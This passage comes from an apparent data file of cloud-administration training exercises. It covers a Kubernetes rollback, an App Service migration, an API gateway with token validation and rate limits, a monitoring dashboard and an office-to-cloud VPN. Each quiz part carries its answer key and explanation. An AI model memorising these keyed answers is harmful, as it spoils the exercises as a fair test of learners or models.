        kind: "order",
        lesson: 5,
        prompt: "Put the steps in order to restore checkout safely and fix the root cause.",
        items: [
          { id: "fix", label: "Add the missing setting to the deployment (from the checkout-config secret) in Git and roll it out" },
          { id: "undo", label: "Run kubectl rollout undo deployment/checkout --namespace shop" },
          { id: "status", label: "Run kubectl rollout status and confirm the pods are 1/1 Ready" },
          { id: "logs", label: "Read the previous logs and note the missing setting" },
          { id: "retest", label: "Redeploy 2.8 and check the pods stay Running" },
        ],
        answer: ["logs", "undo", "status", "fix", "retest"],
        explanation:
          "Lesson 5: find the cause first, then roll back to get customers working while you investigate, confirm the rollout, and fix the deployment rather than editing running pods. Only then try the new release again.",
      },
      {
        id: "mistakes",
        kind: "multi",
        lesson: 5,
        prompt: "Which of these actions would be wrong while fixing this incident? Choose all that apply.",
        options: [
          { id: "edit", label: "Editing the running pod by hand to add the setting" },
          { id: "delete", label: "Deleting the crashing pods again and again" },
          { id: "describe", label: "Running kubectl describe pod and reading the events" },
          { id: "ns", label: "Leaving out --namespace shop and concluding the pods do not exist" },
          { id: "undo", label: "Rolling back with kubectl rollout undo" },
        ],
        answer: ["edit", "delete", "ns"],
        explanation:
          "Lesson 5: a hand-edited pod loses the fix at the next deployment, deleting pods hides the events, and forgetting the namespace makes resources look missing. Describe and rollout undo are exactly the routine the lesson recommends.",
      },
      {
        id: "prevent",
        kind: "table",
        lesson: 4,
        prompt: "Dana asks how to stop a bad release taking the service down. Match each practice to what it gives.",
        columns: ["Practice", "What it gives"],
        rows: [
          { id: "replicas", label: "Run at least two replicas of checkout", cells: [{ id: "replicas-v", column: "What it gives" }] },
          { id: "ready", label: "Add a readiness probe", cells: [{ id: "ready-v", column: "What it gives" }] },
          { id: "test", label: "Try new releases in a non-production cluster first", cells: [{ id: "test-v", column: "What it gives" }] },
        ],
        options: [
          { id: "avail", label: "Some pods stay up while others are replaced or drained" },
          { id: "traffic", label: "Traffic only reaches pods that are ready to serve" },
          { id: "early", label: "Problems are found before customers see them" },
          { id: "sla", label: "A financially backed uptime SLA for the app" },
        ],
        answer: { "replicas-v": "avail", "ready-v": "traffic", "test-v": "early" },
        explanation:
          "Lesson 4: run at least two replicas and give them readiness probes so traffic only goes to ready pods, and try changes in a non-production cluster first. The SLA belongs to the AKS Standard tier's API availability, not to your app.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "app-services-and-serverless",
    slug: "host-the-intranet-on-app-service",
    ticket: {
      id: "REQ-3025",
      title: "Host the Intranet on App Service",
      priority: "Normal",
      from: "Marcus Webb, IT Manager",
      request:
        "Patching the intranet server takes us a weekend, and the VM is ageing. Please plan the move to a managed web app with our own address, HTTPS and a staging slot we can test in first, and tell me what the provider will look after once we have moved.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the current server details and the DNS and plan details.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Intranet move\n\nHi,\nThe intranet is a Node.js website that staff open at intranet.contoso.example. It runs on one Windows VM that we patch by hand. It has a database connection string in its config file. We want a staging copy to test releases on, and the staging copy must never write to the real database.\nThanks, Marcus",
      },
      {
        id: "current",
        title: "The current server",
        kind: "table",
        body:
          "Item | Value\nRuntime | Node.js 20\nHosting | One Windows Server VM, patched by IT\nExtra software | None (the site is plain Node.js code)\nTraffic | Steady office-hours use, about 300 staff\nCustom address | intranet.contoso.example (DNS held by Contoso)",
      },
      {
        id: "plan",
        title: "Plan options from the cloud team's notes",
        kind: "table",
        body:
          "Tier | Dedicated instances | Deployment slots\nFree | No (shared) | No\nBasic | Yes | No\nStandard | Yes | Yes\nPremium | Yes | Yes",
      },
      {
        id: "dns",
        title: "DNS records Contoso can create",
        kind: "table",
        body:
          "Record | Name | Value\nCNAME | intranet | contoso-intranet-001.azurewebsites.net\nTXT | asuid.intranet | (verification ID shown on the app's Custom domains page)\nA | intranet | (an IP address)",
      },
    ],
    parts: [
      {
        id: "platform",
        kind: "single",
        lesson: 5,
        prompt: "Which hosting choice fits the intranet best?",
        options: [
          { id: "a", label: "App Service on a Linux or Windows plan with the Node.js runtime: the site is standard web code and nobody should patch servers." },
          { id: "b", label: "Another VM, because every app needs full operating system control." },
          { id: "c", label: "A serverless function, because the site is used all day and must run for long periods." },
          { id: "d", label: "A VM running a container, to add more things to patch." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: choose App Service for standard web apps and APIs where you only want to deploy code and not patch servers. The site has no extra installed software and steady traffic, so a VM or a function adds work or the wrong model.",
      },
      {
        id: "tier",
        kind: "single",
        lesson: 2,
        prompt: "Which is the lowest tier in the plan table that gives Marcus the staging slot he asked for?",
        options: [
          { id: "free", label: "Free" },
          { id: "basic", label: "Basic" },
          { id: "standard", label: "Standard" },
          { id: "none", label: "None: slots need a separate paid service" },
        ],
        answer: "standard",
        explanation:
          "Lesson 2: deployment slots need the Standard tier or higher. Free and Basic have no slots. Slots run on the same plan as the app, so they share its compute.",
      },
      {
        id: "managed",
        kind: "multi",
        lesson: 1,
        prompt: "After the move to App Service, what does the provider now look after, and what stays with Contoso? Choose what the provider takes over.",
        options: [
          { id: "os", label: "Patching the operating system" },
          { id: "runtime", label: "Patching the web server and the Node.js runtime" },
          { id: "code", label: "Fixing bugs in the intranet's own code" },
          { id: "data", label: "Deciding who may see the intranet's data" },
          { id: "billing", label: "Paying for the plan so Contoso does not" },
        ],
        answer: ["os", "runtime"],
        explanation:
          "Lesson 1: in PaaS the provider patches the OS, the web server and the runtime. You still own your code, its configuration, identities and data, and you pay for the plan.",
      },
      {
        id: "sticky",
        kind: "single",
        lesson: 2,
        prompt: "The staging copy must never write to the production database, even after a swap. What should Marcus do with the database connection string?",
        options: [
          { id: "a", label: "Give each slot its own connection string and mark it as a slot setting, so it stays with its slot when the slots swap." },
          { id: "b", label: "Use one shared connection string that swaps with the code." },
          { id: "c", label: "Put the production connection string in the code so it is always correct." },
          { id: "d", label: "Delete the staging slot after every test." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: by default settings move with the code in a swap. A slot setting (sticky) stays with its slot, so staging keeps pointing at the test database and production keeps its own.",
      },
      {
        id: "domain",
        kind: "table",
        lesson: 2,
        prompt: "Use the DNS table. Choose the record that does each job for the subdomain intranet.contoso.example.",
        columns: ["Job", "Record"],
        rows: [
          { id: "point", label: "Point the subdomain at the app's default hostname", cells: [{ id: "point-v", column: "Record" }] },
          { id: "prove", label: "Prove Contoso owns the domain before Azure accepts it", cells: [{ id: "prove-v", column: "Record" }] },
        ],
        options: [
          { id: "cname", label: "CNAME intranet to contoso-intranet-001.azurewebsites.net" },
          { id: "txt", label: "TXT asuid.intranet with the verification ID" },
          { id: "a", label: "A intranet with an IP address (used for a root domain)" },
        ],
        answer: { "point-v": "cname", "prove-v": "txt" },
        explanation:
          "Lesson 2: a subdomain uses a CNAME to the app's default hostname, plus a TXT record named asuid.<subdomain> that proves ownership. An A record is for a root domain.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 2,
        prompt: "Put the migration steps in order.",
        items: [
          { id: "swap", label: "Swap staging into production" },
          { id: "cert", label: "Create the managed certificate and bind it to the hostname" },
          { id: "plan", label: "Create a Standard plan and the web app with the Node.js runtime" },
          { id: "dns", label: "Create the CNAME and TXT records, then add the custom domain" },
          { id: "stage", label: "Create the staging slot, mark the connection string sticky, deploy and test there" },
          { id: "retire", label: "Retire the old VM once the new site is confirmed" },
        ],
        answer: ["plan", "stage", "swap", "dns", "cert", "retire"],
        explanation:
          "Lessons 1 and 2: create the plan and app first, test in the staging slot, then swap. The custom domain needs the DNS records before it is added, and a certificate can only be created for a hostname that is already added. Retire the VM only after the new site is confirmed.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "api-management-and-integration",
    slug: "publish-an-internal-api-to-partners",
    ticket: {
      id: "REQ-3029",
      title: "Publish an Internal API to Partners Safely",
      priority: "Normal",
      from: "Yusuf Rahman, Head of Partnerships",
      request:
        "A delivery partner needs to call our order API from their systems. Today the API runs on a web app that anyone on the internet can reach. Please publish it through an API gateway with sign-in and call limits, and make sure the partner cannot go around the gateway. I need to know what you will change before the partner's go-live call.",
      requirements: [
        "Use the evidence on this page: Yusuf's note, the current setup, the draft gateway policy and the test results.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Yusuf's note",
        kind: "email",
        body:
          "Subject: Partner access to the order API\n\nHi,\nNorthwind Couriers want to read and update delivery orders from their own systems from next Monday. They will call us over the internet. We cannot let them see other customers' orders, and we cannot have one partner script flooding the API. The order API is at orders-api-001.azurewebsites.net today.\nThanks, Yusuf",
      },
      {
        id: "current",
        title: "The current setup",
        kind: "table",
        body:
          "Item | Today\nOrder API back end | App Service, public network access on, no sign-in on the API\nGateway | None\nAPI Management | Developer tier instance created for a trial, no SLA\nPartner identity | Northwind has an application registered in the company's Microsoft Entra tenant",
      },
      {
        id: "policy",
        title: "The draft gateway policy (API scope)",
        kind: "log",
        body:
          "<policies>\n  <inbound>\n    <validate-jwt header-name=\"Authorization\" failed-validation-httpcode=\"401\">\n      <!-- no issuer or audience configured yet -->\n    </validate-jwt>\n  </inbound>\n  <backend>\n    <base />\n  </backend>\n  <outbound>\n    <base />\n  </outbound>\n</policies>",
      },
      {
        id: "tests",
        title: "Test results from the trial",
        kind: "table",
        body:
          "Test | Expected | Actual\nCall gateway with no token | 401 | 401\nCall gateway with a token for a different audience | 401 | 200\nCall gateway 200 times in a minute with a valid token | 429 | 200 (no limit set)\nCall orders-api-001.azurewebsites.net directly | Blocked | 200 (works, skips the gateway)",
      },
    ],
    parts: [
      {
        id: "why-gateway",
        kind: "single",
        lesson: 1,
        prompt: "Why put an API gateway such as Azure API Management in front of the order API instead of giving the partner the web app's address?",
        options: [
          { id: "a", label: "The gateway applies authentication, limits and other policies to every call and keeps the back end's details hidden." },
          { id: "b", label: "The gateway makes the back end faster by caching all the data permanently." },
          { id: "c", label: "A gateway removes the need to sign callers in at all." },
          { id: "d", label: "The gateway replaces the order API's code." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the gateway receives API calls, applies policies and forwards them to the back end. It adds cost and a hop, so it earns its place when there are outside consumers who need rules applied.",
      },
      {
        id: "tier",
        kind: "single",
        lesson: 1,
        prompt: "The trial used a Developer-tier instance. What is the problem with going live on it?",
        options: [
          { id: "a", label: "The Developer tier is for evaluation and non-production work and has no SLA, so a production partner API needs a tier chosen for production." },
          { id: "b", label: "The Developer tier cannot apply any policies." },
          { id: "c", label: "The Developer tier cannot reach an App Service back end." },
          { id: "d", label: "There is no problem: Developer is the recommended production tier." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the Developer tier has no SLA and one unit. Choose the tier from production needs (SLA, regions, network isolation, call volume), not from price alone.",
      },
      {
        id: "policy-fix",
        kind: "multi",
        lesson: 2,
        prompt: "Two tests failed on the draft policy: a token for a different audience got 200, and 200 rapid calls were all accepted. Which changes fix these? Choose all that apply.",
        options: [
          { id: "aud", label: "Configure validate-jwt with the Entra issuer and the API's audience, plus any required role or claim" },
          { id: "rate", label: "Add a rate-limit policy for each subscription (a call cap per period) that returns 429 when exceeded" },
          { id: "bigger", label: "Raise the App Service plan size so it copes with floods" },
          { id: "hide", label: "Hide the Authorization header from the back end by deleting it" },
          { id: "delete", label: "Delete the inbound section so the policy is simpler" },
        ],
        answer: ["aud", "rate"],
        explanation:
          "Lesson 2: validate-jwt must check the signature, issuer, audience and claims, not only that a token exists. rate-limit (or quota) returns 429 above the limit. A bigger plan does not stop one caller flooding the API.",
      },
      {
        id: "status-codes",
        kind: "table",
        lesson: 2,
        prompt: "After the fix, what status code should each test return?",
        columns: ["Test", "Status code"],
        rows: [
          { id: "none", label: "No token at all", cells: [{ id: "none-v", column: "Status code" }] },
          { id: "flood", label: "A valid token, above the rate limit", cells: [{ id: "flood-v", column: "Status code" }] },
          { id: "aud", label: "A token with the wrong audience", cells: [{ id: "aud-v", column: "Status code" }] },
          { id: "ok", label: "A valid token, inside the limit", cells: [{ id: "ok-v", column: "Status code" }] },
        ],
        options: [
          { id: "c200", label: "200 OK" },
          { id: "c401", label: "401 Unauthorized" },
          { id: "c429", label: "429 Too Many Requests" },
          { id: "c500", label: "500 Internal Server Error" },
        ],
        answer: { "none-v": "c401", "flood-v": "c429", "aud-v": "c401", "ok-v": "c200" },
        explanation:
          "Lesson 2: a missing or invalid token is rejected with 401 before the back end sees it, exceeding a limit returns 429, and a valid call inside the limit gets the normal 200. A policy error would return 500, which is a sign the policy needs fixing.",
      },
      {
        id: "private",
        kind: "multi",
        lesson: 3,
        prompt: "The last test showed the partner could skip the gateway by calling the web app directly. Which steps keep the back end private? Choose all that apply.",
        options: [
          { id: "pe", label: "Turn off public network access on the back end, or restrict it to the gateway, and reach it over a private route such as a private endpoint" },
          { id: "dns", label: "Make sure DNS resolves the back end's name to its private address for the gateway" },
          { id: "keep", label: "Keep the back end public because the gateway checks tokens anyway" },
          { id: "key", label: "Rely on the subscription key to stop direct calls to the web app" },
          { id: "hidename", label: "Rename the web app so nobody finds the address" },
        ],
        answer: ["pe", "dns"],
        explanation:
          "Lesson 3: policies do not protect a back end that is directly reachable. Turn off public access or restrict it to the gateway, use a private route, and fix DNS so callers get the private address. A subscription key identifies a consumer; it is not a network control.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 2,
        prompt: "Put the go-live steps in order.",
        items: [
          { id: "retest", label: "Re-run the four tests and record the 401, 401, 429 and 200 results in the change ticket" },
          { id: "tier", label: "Create the production-tier gateway and import the order API from its OpenAPI definition" },
          { id: "lock", label: "Lock the back end to the gateway and confirm a direct call is blocked" },
          { id: "product", label: "Add the API to a product and give Northwind a subscription" },
          { id: "policy", label: "Add the validate-jwt and rate-limit policies with the correct issuer and audience" },
        ],
        answer: ["tier", "policy", "product", "lock", "retest"],
        explanation:
          "Lessons 1 to 3: build the gateway and import the API, add the policies, give the partner a product subscription, close the direct route to the back end, and only then run the full test set and record the results.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "monitoring-with-azure-monitor-and-cloudwatch",
    slug: "build-a-health-dashboard",
    ticket: {
      id: "REQ-3042",
      title: "Build a Health Dashboard",
      priority: "Normal",
      from: "Hannah Brooks, Operations Director",
      request:
        "I want to look at one page and know if anything is wrong. Right now I find out a server is in trouble when someone phones me. Please put CPU, memory, disk and availability on one dashboard with clear thresholds, and share it with the IT team.",
      requirements: [
        "CPU, memory, disk and availability",
        "One dashboard",
        "Clear thresholds",
        "Shared with the team",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Hannah's note",
        kind: "email",
        body:
          "Subject: One page for server health\n\nHi,\nLast month vm-files01 ran out of disk space on a Friday night and nobody knew until Monday. I would like one page that tells me, in a few seconds, whether anything is wrong. The IT team (about six people) should all be able to open it, but I do not want to give them the ability to change the servers. Our servers are in the rg-prod resource group.\nThanks, Hannah",
      },
      {
        id: "portal",
        title: "What the portal shows today for vm-files01",
        kind: "table",
        body:
          "Metric | Available without setup?\nPercentage CPU | Yes (host metric)\nNetwork In / Network Out | Yes (host metric)\nDisk Read / Write Operations | Yes (host metric)\nAvailable Memory | No: nothing collected\nLogical disk free space | No: nothing collected",
      },
      {
        id: "usage",
        title: "A week of normal behaviour (vm-files01)",
        kind: "table",
        body:
          "Signal | Usual | Highest this week\nCPU, 5-minute average | 15% | 62%\nMemory available | 55% free | 38% free\nD: drive free space | 24% free | 21% free, falling about 1% a day\nAgent heartbeat | every minute | one gap of 2 minutes during patching",
      },
      {
        id: "heartbeat",
        title: "Heartbeat query result in the workspace",
        kind: "log",
        body:
          "Heartbeat\n| summarize LastSeen = max(TimeGenerated) by Computer\n| order by LastSeen asc\n\nComputer      LastSeen (UTC)\nvm-web02      2026-12-18 09:41\nvm-app01      2026-12-19 09:58\nvm-files01    2026-12-19 09:59\n\nNow: 2026-12-19 10:00 UTC",
      },
    ],
    parts: [
      {
        id: "data-type",
        kind: "single",
        lesson: 1,
        prompt: "Hannah wants to know that a disk is nearly full before it fails. Which kind of data answers that on a dashboard?",
        options: [
          { id: "a", label: "A metric: free space sampled over time, which is cheap to graph and can raise an alert" },
          { id: "b", label: "A log: search the event log for the word \"full\" every morning" },
          { id: "c", label: "A trace of one request through the application" },
          { id: "d", label: "The activity log, because it records everything that happens in the VM" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a metric tells you that something is wrong, is small and fast to query, and suits graphs and alerts. Logs explain why afterwards. The activity log records what was done to the resource, not what happens inside the guest.",
      },
      {
        id: "gap",
        kind: "table",
        lesson: 3,
        prompt: "Using the portal table, say where each signal comes from for vm-files01.",
        columns: ["Source"],
        rows: [
          { id: "cpu", label: "Percentage CPU", cells: [{ id: "cpu-src", column: "Source" }] },
          { id: "mem", label: "Memory available", cells: [{ id: "mem-src", column: "Source" }] },
          { id: "disk", label: "D: drive free space", cells: [{ id: "disk-src", column: "Source" }] },
        ],
        options: [
          { id: "host", label: "Host metric (automatic)" },
          { id: "guest", label: "Guest metric (needs an agent)" },
          { id: "activity", label: "Activity log" },
        ],
        answer: { "cpu-src": "host", "mem-src": "guest", "disk-src": "guest" },
        explanation:
          "Lesson 3: the hypervisor sees CPU, network and disk operations from outside, so those are free. Memory and free space inside a volume are only visible to software in the guest operating system, so they need an agent.",
      },
      {
        id: "collect",
        kind: "order",
        lesson: 6,
        prompt: "Put the steps in order so memory and disk data reach the workspace.",
        items: [
          { id: "check", label: "Query the workspace for recent Perf data from vm-files01 and confirm it is arriving" },
          { id: "assoc", label: "Associate the rule with vm-files01" },
          { id: "agent", label: "Install the Azure Monitor Agent extension on the VM" },
          { id: "rule", label: "Create a data collection rule with the counters and the workspace destination" },
        ],
        answer: ["rule", "agent", "assoc", "check"],
        explanation:
          "Lessons 3 and 6: define what to collect and where to send it (the rule), put the agent on the machine, link the two with an association, then verify. The agent collects nothing until a rule is associated, and a quiet line is not proof of health.",
      },
      {
        id: "counters",
        kind: "multi",
        lesson: 3,
        prompt: "Which counters should the rule collect so the dashboard can show memory and disk? Choose all that apply.",
        options: [
          { id: "mem", label: "\\Memory\\Available MBytes" },
          { id: "disk", label: "\\LogicalDisk(_Total)\\% Free Space" },
          { id: "cpu", label: "\\Processor(_Total)\\% Processor Time" },
          { id: "all", label: "Every event log at full detail, to be safe" },
          { id: "net", label: "Nothing: host metrics already include memory and free space" },
        ],
        answer: ["mem", "disk", "cpu"],
        explanation:
          "Lesson 3 lists these three counters as the essentials. Collecting every log at full detail raises cost and noise (lesson 6), and host metrics do not include memory or free space.",
      },
      {
        id: "thresholds",
        kind: "single",
        lesson: 5,
        prompt: "Choose warning and critical thresholds for D: drive free space on vm-files01, using the week of normal behaviour.",
        options: [
          { id: "a", label: "Warning at 20% free, critical at 10% free" },
          { id: "b", label: "Warning at 50% free, critical at 40% free" },
          { id: "c", label: "Warning at 5% free, critical at 1% free" },
          { id: "d", label: "No thresholds: let Hannah judge each number" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: set thresholds from normal behaviour, above its usual peak, with 20% and 10% free as a common start. The drive normally sits near 24% and is falling about 1% a day, so a 20% warning fires in days, while 50% would be permanently red and 5% would leave no time to react.",
      },
      {
        id: "tiles",
        kind: "multi",
        lesson: 5,
        prompt: "Which tiles belong on the first version of the dashboard? Choose all that apply.",
        options: [
          { id: "hb", label: "Heartbeat age per server, so a silent VM stands out" },
          { id: "cpu", label: "CPU, 5-minute average, with the warning line drawn" },
          { id: "mem", label: "Memory available, with units and thresholds" },
          { id: "disk", label: "Disk free space for each volume" },
          { id: "forty", label: "Every metric the VMs expose, in case it is useful later" },
        ],
        answer: ["hb", "cpu", "mem", "disk"],
        explanation:
          "Lessons 4 and 5: start with availability, CPU, memory and disk space and label units and thresholds. Putting every metric on the page answers no question at a glance.",
      },
      {
        id: "silent",
        kind: "single",
        lesson: 5,
        prompt: "In the heartbeat result, which server needs attention first, and why?",
        options: [
          { id: "web02", label: "vm-web02: its last heartbeat is about 24 hours old, so it is down or its agent has stopped; no data is not the same as healthy" },
          { id: "app01", label: "vm-app01: it reported 2 minutes ago, which is too recent to trust" },
          { id: "files01", label: "vm-files01: it is the newest, so it must have just restarted" },
          { id: "none", label: "None: the graphs would simply show flat lines, which means healthy" },
        ],
        answer: "web02",
        explanation:
          "Lessons 3 and 5: a silent VM looks like a healthy one on a graph until you notice the line ends. A heartbeat that is older than the 15-minute critical level means a broken agent or a machine that is down.",
      },
      {
        id: "design",
        kind: "multi",
        lesson: 4,
        prompt: "Which design choices make the dashboard readable in ten seconds? Choose all that apply.",
        options: [
          { id: "tl", label: "Put the most important signal at the top left" },
          { id: "range", label: "Use the same time range on every chart" },
          { id: "units", label: "Label units and draw the threshold lines" },
          { id: "status", label: "Show a simple healthy or unhealthy status tile beside the trends" },
          { id: "mixed", label: "Give each chart a different time range to show more history" },
        ],
        answer: ["tl", "range", "units", "status"],
        explanation:
          "Lesson 4: the good rules are most important signal top left, one time range, labelled units with thresholds, and current status next to the trends. Different ranges make graphs impossible to compare.",
      },
      {
        id: "share",
        kind: "single",
        lesson: 4,
        prompt: "How should the dashboard be shared so the IT team can open it but not change the servers?",
        options: [
          { id: "a", label: "Publish it to a shared resource group (not a private dashboard) and give the IT team group a read-only role such as Reader there" },
          { id: "b", label: "Leave it as a private dashboard and send everyone screenshots" },
          { id: "c", label: "Give the IT team Owner on the subscription so they can see it" },
          { id: "d", label: "Email Hannah's sign-in details to the team" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: an Azure dashboard is a resource, so you publish it to a resource group and give people an RBAC role there. Reader lets them view it without changing anything. A private dashboard that nobody else can open is a listed mistake, and shared sign-ins are never acceptable.",
      },
      {
        id: "aws",
        kind: "single",
        lesson: 2,
        prompt: "The company later adds a few AWS instances. Which pair is the correct equivalent of the Azure pieces used here (Log Analytics workspace and Azure Monitor Agent)?",
        options: [
          { id: "a", label: "CloudWatch Logs and the CloudWatch agent" },
          { id: "b", label: "CloudTrail and the CloudWatch agent" },
          { id: "c", label: "CloudWatch Alarms and CloudTrail" },
          { id: "d", label: "There is no AWS equivalent" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: the AWS log store is CloudWatch Logs and the in-VM collector is the CloudWatch agent. CloudTrail is the equivalent of the Azure activity log: who called the API, not what the software wrote.",
      },
      {
        id: "owner",
        kind: "order",
        lesson: 5,
        prompt: "Put the hand-over steps in order.",
        items: [
          { id: "note", label: "Tell the team where the dashboard lives, who owns it and when it is reviewed" },
          { id: "show", label: "Show it to Hannah and simplify it if she cannot tell in ten seconds whether anything is wrong" },
          { id: "build", label: "Build the dashboard with the agreed tiles and thresholds and publish it to the shared resource group" },
          { id: "review", label: "Review it weekly for the first month and remove tiles nobody uses" },
        ],
        answer: ["build", "show", "note", "review"],
        explanation:
          "Lessons 4 and 5: build and publish, test it on the person who asked, tell the team where it is and who owns it (a dashboard with no owner decays), then review it and prune unused tiles.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "vpn-and-private-connectivity",
    slug: "cloud-connect-the-office-to-the-cloud",
    ticket: {
      id: "REQ-3032",
      title: "Connect the Office to the Cloud",
      priority: "Normal",
      from: "Marcus Webb, IT Manager",
      request:
        "About 20 staff at head office need to open files on cloud servers without those servers being on the internet, and three administrators need access from home. Choose the connection, plan it, and tell me what happens if it fails.",
      requirements: [
        "Encrypted connection",
        "Works with one office firewall",
        "Cost estimate",
        "Plan for failure",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Office to cloud\n\nHi,\nThe office has one firewall that supports IPsec, with the public address 203.0.113.10 and a 500 Mbps internet line. The cloud network vnet-hub (10.20.0.0/16) is in West Europe. Staff must open \\\\fileserver.cloud.internal by name. The data is business-sensitive but not regulated, and an hour of downtime is acceptable. Budget is tight.\nThanks, Marcus",
      },
      {
        id: "ranges",
        title: "Address ranges",
        kind: "table",
        body:
          "Network | Range\nHead office LAN | 192.168.0.0/16\nvnet-hub (cloud) | 10.20.0.0/16\nProposed gateway subnet | 10.20.255.0/27\nAdministrator VPN client pool (proposed) | 172.16.201.0/24",
      },
      {
        id: "first",
        title: "Last attempt by a contractor",
        kind: "log",
        body:
          "$ az network vnet subnet create --name gw-subnet --vnet-name vnet-hub --address-prefixes 10.20.255.0/27 ...\nError: Subnet type not supported. A gateway subnet must be named GatewaySubnet.\n\n$ az network vpn-connection show --name cn-office --query connectionStatus\n\"NotConnected\"\n(the shared key on the office firewall was typed by hand, and nobody has checked it matches the one on the connection)",
      },
    ],
    parts: [
      {
        id: "choice",
        kind: "single",
        lesson: 1,
        prompt: "Which connection should Marcus get for the 20 office staff?",
        options: [
          { id: "a", label: "A route-based site-to-site IPsec VPN between the office firewall and a cloud VPN gateway." },
          { id: "b", label: "An ExpressRoute or Direct Connect circuit, because private is always better." },
          { id: "c", label: "Public IP addresses on the file servers, protected by a strong password." },
          { id: "d", label: "A point-to-site VPN on every staff laptop." },
        ],
        answer: "a",
        explanation:
          "Lessons 1 and 5: for a small office with an IPsec-capable firewall, a site-to-site VPN is the cheapest connection that meets the need. A dedicated circuit takes weeks and costs more than 20 users and an hour of tolerated downtime justify, and public IPs defeat the purpose.",
      },
      {
        id: "overlap",
        kind: "table",
        lesson: 1,
        prompt: "Check each cloud range against the office range 192.168.0.0/16. Does it overlap?",
        columns: ["Range", "Overlaps the office range?"],
        rows: [
          { id: "r1", label: "10.20.0.0/16 (vnet-hub)", cells: [{ id: "r1", column: "Overlaps the office range?" }] },
          { id: "r2", label: "192.168.5.0/24", cells: [{ id: "r2", column: "Overlaps the office range?" }] },
          { id: "r3", label: "172.16.201.0/24 (client pool)", cells: [{ id: "r3", column: "Overlaps the office range?" }] },
          { id: "r4", label: "192.168.0.0/16", cells: [{ id: "r4", column: "Overlaps the office range?" }] },
        ],
        options: [
          { id: "ok", label: "No overlap: safe to use" },
          { id: "inside", label: "Overlaps: it sits inside the office range" },
          { id: "same", label: "Overlaps: it is the same range" },
          { id: "contains", label: "Overlaps: it contains the office range" },
        ],
        answer: { r1: "ok", r2: "inside", r3: "ok", r4: "same" },
        explanation:
          "Lesson 1: the ranges on both sides must not overlap or the router cannot tell where an address belongs. 10.20.0.0/16 and 172.16.201.0/24 are separate from 192.168.0.0/16.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 2,
        prompt: "Put the Azure build in the order the module teaches it.",
        items: [
          { id: "connect", label: "Create the connection with the shared key" },
          { id: "test", label: "Check the connection status, then test by IP address and by name" },
          { id: "subnet", label: "Create the GatewaySubnet (a /27 or larger)" },
          { id: "local", label: "Create the local network gateway describing the office" },
          { id: "gateway", label: "Create the public IP and the VPN gateway, which takes 30 minutes or more" },
        ],
        answer: ["subnet", "gateway", "local", "connect", "test"],
        explanation:
          "Lesson 2: the gateway needs its reserved subnet and a public IP, the local network gateway describes the office side, and the connection links the two with the shared key. Start the gateway early because it is slow, and test only when the tunnel is up.",
      },
      {
        id: "faults",
        kind: "table",
        lesson: 2,
        prompt: "Match each symptom to its most likely cause.",
        columns: ["Symptom", "Cause"],
        rows: [
          { id: "name", label: "Azure refuses the subnet for the gateway", cells: [{ id: "name", column: "Cause" }] },
          { id: "key", label: "The connection stays NotConnected", cells: [{ id: "key", column: "Cause" }] },
          { id: "back", label: "The tunnel is up but the cloud has no route back to the office LAN", cells: [{ id: "back", column: "Cause" }] },
          { id: "dns", label: "The tunnel is up, but staff cannot find fileserver.cloud.internal by name", cells: [{ id: "dns", column: "Cause" }] },
        ],
        options: [
          { id: "gwname", label: "The subnet is not named exactly GatewaySubnet" },
          { id: "sharedkey", label: "The shared keys on the two sides differ, or the office device is not set up" },
          { id: "localranges", label: "The local network gateway lists the wrong office address ranges" },
          { id: "dnsfwd", label: "No DNS path between the two sides, such as a conditional forwarder" },
          { id: "sku", label: "The gateway SKU is too small" },
        ],
        answer: { name: "gwname", key: "sharedkey", back: "localranges", dns: "dnsfwd" },
        explanation:
          "Lessons 1 and 2: the gateway subnet must be called GatewaySubnet, both ends need the identical shared key, the local network gateway tells Azure which ranges live at the office, and names need DNS between the two sides.",
      },
      {
        id: "admins",
        kind: "single",
        lesson: 3,
        prompt: "How should the three administrators connect from home?",
        options: [
          { id: "a", label: "A point-to-site VPN on the same gateway with OpenVPN and Microsoft Entra ID sign-in, using a client address pool such as 172.16.201.0/24 that overlaps nothing else." },
          { id: "b", label: "One shared certificate for all three, so revoking is easy." },
          { id: "c", label: "A client pool of 10.20.5.0/24, inside the hub network." },
          { id: "d", label: "Give every employee point-to-site access in case it is needed." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: Entra ID sign-in brings conditional access and multifactor authentication, the pool must not overlap the network, the office or other pools, shared certificates make revoking one person impossible, and only administrators need this access.",
      },
      {
        id: "circuit",
        kind: "multi",
        lesson: 4,
        prompt: "Marcus asks about ExpressRoute and Direct Connect. Which statements are true? Choose all that apply.",
        options: [
          { id: "private", label: "The traffic does not cross the public internet, but it is not encrypted by default" },
          { id: "lead", label: "It needs a connectivity provider, a contract and weeks of lead time, and has monthly fees" },
          { id: "two", label: "Production designs use two circuits or locations, often with a VPN as backup" },
          { id: "enc", label: "A private circuit is always encrypted by the cloud" },
          { id: "one", label: "A single circuit is highly available" },
          { id: "hour", label: "It can be ordered and working within an hour" },
        ],
        answer: ["private", "lead", "two"],
        explanation:
          "Lesson 4: a dedicated circuit gives steadier speed and delay, but private does not mean encrypted, it is slow and costly to order and one circuit is a single point of failure.",
      },
      {
        id: "failure",
        kind: "multi",
        lesson: 6,
        prompt: "Marcus wants a plan for failure. Which parts belong in it? Choose all that apply.",
        options: [
